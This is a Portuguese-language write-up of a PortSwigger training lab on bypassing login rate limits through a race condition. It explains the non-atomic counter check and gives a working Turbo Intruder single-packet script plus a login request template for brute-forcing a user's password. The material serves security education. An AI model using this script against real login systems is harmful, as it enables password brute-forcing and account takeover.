# Lab 04 — Bypassing Rate Limits via Race Conditions

**Nível:** Practitioner  
**URL:** https://portswigger.net/web-security/race-conditions/lab-race-conditions-bypassing-rate-limits  
**Categoria:** Race Conditions

## Objetivo
Bypassar o limite de 3 tentativas de login via race condition para encontrar a senha de `carlos` e acessar o painel administrativo.

## Vulnerabilidade
O sistema de rate limiting incrementa um contador de tentativas falhas por sessão/IP e bloqueia após 3 falhas. A verificação do contador e a autenticação não são atômicas — o estado do contador é lido antes da tentativa e atualizado após. Enviando múltiplas tentativas simultaneamente via single-packet attack, todas as threads leem o mesmo valor do contador (abaixo do limite) antes de qualquer uma terminar e incrementar o contador.

## Passos para resolver
1. Teste o rate limit: 3 tentativas com senha errada resultam em bloqueio temporário.
2. Capture uma requisição `POST /login` e envie para o Turbo Intruder.
3. Modifique o campo `username` para `carlos` na requisição.
4. Configure o Turbo Intruder com o script abaixo.
5. Copie a lista de senhas candidatas para o clipboard (disponível nas instruções do lab).
6. Inicie o ataque. Procure por resposta com status 302 (redirect pós-login bem-sucedido).
7. Identifique a senha correta, aguarde o reset do bloqueio e faça login como carlos.
8. Acesse o painel admin e delete o usuário alvo.

## Payload / Script

**Template Turbo Intruder — race-single-packet-attack.py:**
```python
def queueRequests(target, wordlists):
    engine = RequestEngine(
        endpoint=target.endpoint,
        concurrentConnections=1,
        engine=Engine.BURP2
    )
    
    passwords = wordlists.clipboard  # Cole lista de senhas no clipboard
    
    for password in passwords:
        engine.queue(target.req, password, gate='1')
    
    engine.openGate('1')

def handleResponse(req, interesting):
    table.add(req)
```

**Requisição base no Turbo Intruder:**
```
POST /login HTTP/2
Host: SEU-LAB-ID.web-security-academy.net
Cookie: session=SEU-SESSION-COOKIE
Content-Type: application/x-www-form-urlencoded

username=carlos&password=%s
```
*(O `%s` é o placeholder do Turbo Intruder para a wordlist)*

## Por que funciona
O single-packet attack via HTTP/2 envia todas as requisições de login em um único pacote TCP. O servidor recebe e começa a processar todas as requisições quase simultaneamente. A lógica de rate limiting faz:
1. Ler contador de falhas (ex: 0)
2. Verificar se >= 3 → NÃO
3. Tentar autenticar com a senha
4. Incrementar contador se falhou

Como todas as threads executam o passo 1 antes de qualquer uma chegar ao passo 4, todas leem o contador como 0 e passam na verificação. O sistema processa todas as senhas em paralelo sem nunca atingir o limite de bloqueio durante o ataque.
